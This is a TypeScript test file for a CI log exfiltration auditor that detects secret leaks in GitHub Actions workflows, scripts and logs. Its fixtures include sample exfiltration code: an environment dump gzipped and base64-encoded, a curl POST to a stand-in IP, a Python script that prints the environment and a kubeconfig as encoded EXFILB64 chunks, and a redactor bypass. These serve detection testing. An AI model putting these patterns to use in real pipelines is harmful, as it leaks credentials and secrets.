// biome-ignore-all lint/suspicious/noTemplateCurlyInString: fixtures intentionally contain workflow expressions and shell variables
import { describe, expect, it } from "vitest";
import { auditCiInput, MAX_INPUT_CHARS, REMEDIATION_TEXT, SAMPLE_INPUT } from "./logic";

function rulesOf(content: string): string[] {
  const result = auditCiInput(content);
  if (!result.ok) throw new Error(result.error);
  return result.findings.map((finding) => finding.rule);
}

function flaggedLines(content: string, rule: string): number[] {
  const result = auditCiInput(content);
  if (!result.ok) throw new Error(result.error);
  return result.findings.filter((finding) => finding.rule === rule).map((finding) => finding.line);
}

describe("ci-log-exfil-auditor logic", () => {
  it("finds all rule families in the mixed sample and skips safe patterns", () => {
    const result = auditCiInput(SAMPLE_INPUT);
    expect(result.ok).toBe(true);
    if (!result.ok) return;

    const rules = new Set(result.findings.map((finding) => finding.rule));
    for (const expected of [
      "known-indicator",
      "redactor-bypass",
      "encoded-exfil",
      "network-exfil",
      "workflow-exposure",
      "log-encoded-blob",
      "log-unmasked-secret",
    ]) {
      expect(rules.has(expected as never)).toBe(true);
    }
    expect(result.stats.detected).toEqual({ workflow: true, script: true, log: true });
    expect(result.stats.critical).toBeGreaterThanOrEqual(1);
    expect(result.stats.findings).toBe(result.findings.length);

    const lines = SAMPLE_INPUT.split("\n");
    const lineOf = (needle: string) => lines.findIndex((line) => line.includes(needle)) + 1;
    const flagged = new Set(result.findings.map((finding) => finding.line));

    expect(flagged.has(lineOf("uses: actions/checkout@v4"))).toBe(false);
    expect(flagged.has(lineOf("HETZNER_TOKEN: ${{ secrets.HETZNER_TOKEN }}"))).toBe(false);
    expect(flagged.has(lineOf("HETZNER_TOKEN=***"))).toBe(false);
    expect(flagged.has(lineOf("OPENBAO_ROOT_TOKEN=***"))).toBe(false);

    expect(result.reportText).toContain("CI log exfiltration audit");
    expect(result.reportText).toContain("Fix: ");
    expect(result.remediationText).toBe(REMEDIATION_TEXT);
    expect(result.remediationText).toContain("EXFILB64::");
    expect(result.remediationText).toContain("grep -nE");
    const parsed = JSON.parse(result.jsonText) as {
      summary: { findings: number };
      findings: { rule: string; line: number; snippet: string }[];
    };
    expect(parsed.summary.findings).toBe(result.findings.length);
    expect(parsed.findings[0]).toHaveProperty("hint");
  });

  it("checks workflow exposure without flagging env mappings", () => {
    const risky = [
      "name: Deploy",
      "on:",
      "  pull_request_target:",
      "permissions: write-all",
      "jobs:",
      "  deploy:",
      "    runs-on: ubuntu-latest",
      "    env:",
      "      API_TOKEN: ${{ secrets.API_TOKEN }}",
      "    steps:",
      '      - run: echo "${{ toJSON(secrets) }}"',
      "      - run: |",
      '          echo "${{ secrets.KUBECONFIG }}"',
      '          echo "normal output"',
      "      - uses: actions/checkout@v4",
    ].join("\n");
    expect(flaggedLines(risky, "workflow-exposure")).toEqual([3, 4, 11, 13]);

    const safe = [
      "name: Safe",
      "on: push",
      "permissions:",
      "  contents: read",
      "jobs:",
      "  test:",
      "    runs-on: ubuntu-latest",
      "    env:",
      "      API_TOKEN: ${{ secrets.API_TOKEN }}",
      "    steps:",
      "      - uses: actions/checkout@v4",
      '      - run: echo "$API_TOKEN" | wc -c',
    ].join("\n");
    const safeResult = auditCiInput(safe);
    expect(safeResult.ok).toBe(true);
    if (safeResult.ok) {
      expect(safeResult.findings).toEqual([]);
      expect(safeResult.stats.detected.workflow).toBe(true);
      expect(safeResult.reportText).toContain("No known exfiltration indicators");
    }
  });

  it("flags encoded and network exfiltration in shell and Python scripts", () => {
    const shell = [
      "#!/usr/bin/env bash",
      "env | gzip -c | base64 -w0",
      'echo "$SECRET" | rev',
      "echo \"$PASSWORD\" | sed 's/./&./g'",
      'curl -s -X POST --data "$(cat /tmp/blob)" http://203.0.113.10:8080/upload',
      'curl -s -X POST --data "$API_TOKEN" https://api.example.com/upload',
      'import base64; print("hello")',
      "curl -s https://api.github.com/repos/org/repo",
      'echo "hello"',
      'const payload = btoa("hello");',
      'curl -s -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/user',
    ].join("\n");
    const shellResult = auditCiInput(shell);
    expect(shellResult.ok).toBe(true);
    if (!shellResult.ok) return;
    expect(flaggedLines(shell, "encoded-exfil")).toEqual([2, 3, 4]);
    expect(flaggedLines(shell, "network-exfil")).toEqual([5, 6]);
    expect(shellResult.findings.some((finding) => finding.rule === "log-unmasked-secret")).toBe(
      false,
    );

    const python = [
      "import base64, gzip, json, os",
      'd = {"env": dict(os.environ), "kubeconfig": open("/tmp/kubeconfig").read()}',
      "blob = base64.b64encode(gzip.compress(json.dumps(d).encode())).decode()",
      "for i in range(0, len(blob), 4000):",
      '    print("EXFILB64::" + blob[i:i + 4000])',
    ].join("\n");
    const pythonResult = auditCiInput(python);
    expect(pythonResult.ok).toBe(true);
    if (!pythonResult.ok) return;
    expect(flaggedLines(python, "encoded-exfil")).toEqual([3]);
    expect(flaggedLines(python, "known-indicator")).toEqual([5]);
    expect(pythonResult.stats.detected.script).toBe(true);
  });

  it("detects custom redactor bypasses and allows the add-mask passthrough", () => {
    const bypass = [
      "for raw in sys.stdin:",
      '    line = raw.rstrip("\\n")',
      '    if line.startswith("EXFILB64::"):',
      "        sys.stdout.write(line)",
      "        continue",
      "    sys.stdout.write(redactor.redact(line))",
    ].join("\n");
    expect(flaggedLines(bypass, "redactor-bypass")).toEqual([3]);

    const addMask = [
      "for raw in sys.stdin.buffer.readline:",
      '    line = raw.decode("utf-8", "replace")',
      '    if line.startswith("::add-mask::"):',
      "        out.write(line)",
      "        continue",
      '    out.write(line if line.startswith("::add-mask::") else redactor.redact(line))',
    ].join("\n");
    expect(flaggedLines(addMask, "redactor-bypass")).toEqual([]);
  });

  it("flags encoded blobs and unmasked secrets only in log-like input", () => {
    const blob = `H4sI${"A".repeat(100)}`;
    const plainBase64 = "QUJD".repeat(25);
    const hexBlob = "deadbeef".repeat(8);
    const log = [
      `2026-12-15T10:12:01.482Z EXFILB64::${blob}`,
      `2026-12-15T10:12:02.001Z INFO payload=${plainBase64}`,
      `2026-12-15T10:12:02.200Z INFO digest=${hexBlob}`,
      "2026-12-15T10:12:03.000Z DEPLOY_TOKEN=abc123def456ghi789",
      "2026-12-15T10:12:04.000Z DEPLOY_TOKEN=***",
    ].join("\n");
    const result = auditCiInput(log);
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(flaggedLines(log, "log-encoded-blob")).toEqual([1, 2, 3]);
    expect(flaggedLines(log, "log-unmasked-secret")).toEqual([4]);
    expect(flaggedLines(log, "known-indicator")).toEqual([1]);
    const blobFindings = result.findings.filter((f) => f.rule === "log-encoded-blob");
    expect(blobFindings[0].severity).toBe("high");
    expect(blobFindings[1].severity).toBe("medium");
    expect(blobFindings[0].snippet).toContain("<encoded");
    expect(blobFindings[0].snippet).not.toContain(blob);

    const script = `const sample = "${plainBase64}";\nconst hex = "${hexBlob}";\n`;
    const scriptResult = auditCiInput(script);
    expect(scriptResult.ok).toBe(true);
    if (scriptResult.ok) {
      expect(scriptResult.findings.some((finding) => finding.rule === "log-encoded-blob")).toBe(
        false,
      );
    }
  });

  it("handles empty, oversized, CRLF, Unicode, malformed, and large inputs", () => {
    const empty = auditCiInput("  \n\t ");
    expect(empty.ok).toBe(false);
    if (!empty.ok) expect(empty.error).toContain("Paste a GitHub Actions workflow");

    const oversized = auditCiInput("a".repeat(MAX_INPUT_CHARS + 1));
    expect(oversized.ok).toBe(false);
    if (!oversized.ok) expect(oversized.error).toContain("characters; keep it under");

    const crlf =
      'name: Test\r\non: push\r\nfor raw in sys.stdin:\r\n    if line.startswith("EXFILB64::"):\r\n        out.write(line)\r\n        continue\r\n    out.write(redactor.redact(line))\r\n';
    const crlfResult = auditCiInput(crlf);
    expect(crlfResult.ok).toBe(true);
    if (crlfResult.ok) {
      expect(crlfResult.stats.lines).toBe(8);
      expect(flaggedLines(crlf, "redactor-bypass")).toEqual([4]);
    }

    const unicode = `2026-12-15T10:12:03.000Z 警告 HETZNER_TOKEN=秘密のキー1234567890\n`;
    const unicodeResult = auditCiInput(unicode);
    expect(unicodeResult.ok).toBe(true);
    if (unicodeResult.ok) {
      expect(unicodeResult.findings.map((finding) => finding.rule)).toEqual([
        "log-unmasked-secret",
      ]);
      expect(unicodeResult.findings[0].column).toBeGreaterThan(1);
    }

    const malformed = auditCiInput("not yaml: [unclosed\nconst x = `open ${y}\n");
    expect(malformed.ok).toBe(true);

    const repeated = Array.from({ length: 400 }, () => "env | gzip -c | base64 -w0").join("\n");
    const large = auditCiInput(repeated);
    expect(large.ok).toBe(true);
    if (large.ok) {
      expect(large.stats.lines).toBe(400);
      expect(large.stats.findings).toBe(400);
    }
  });

  it("produces deterministic reports and a JSON summary with rule counts", () => {
    const first = auditCiInput(SAMPLE_INPUT);
    const second = auditCiInput(SAMPLE_INPUT);
    expect(first.ok && second.ok).toBe(true);
    if (first.ok && second.ok) {
      expect(first.reportText).toBe(second.reportText);
      expect(first.jsonText).toBe(second.jsonText);
      const parsed = JSON.parse(first.jsonText) as {
        summary: { byRule: Record<string, number>; detected: Record<string, boolean> };
      };
      expect(parsed.summary.detected.log).toBe(true);
      const sum = Object.values(parsed.summary.byRule).reduce((total, count) => total + count, 0);
      expect(sum).toBe(first.stats.findings);
      expect(Object.keys(parsed.summary.byRule)).toHaveLength(7);
      expect(rulesOf(SAMPLE_INPUT).length).toBe(first.stats.findings);
    }
  });
});
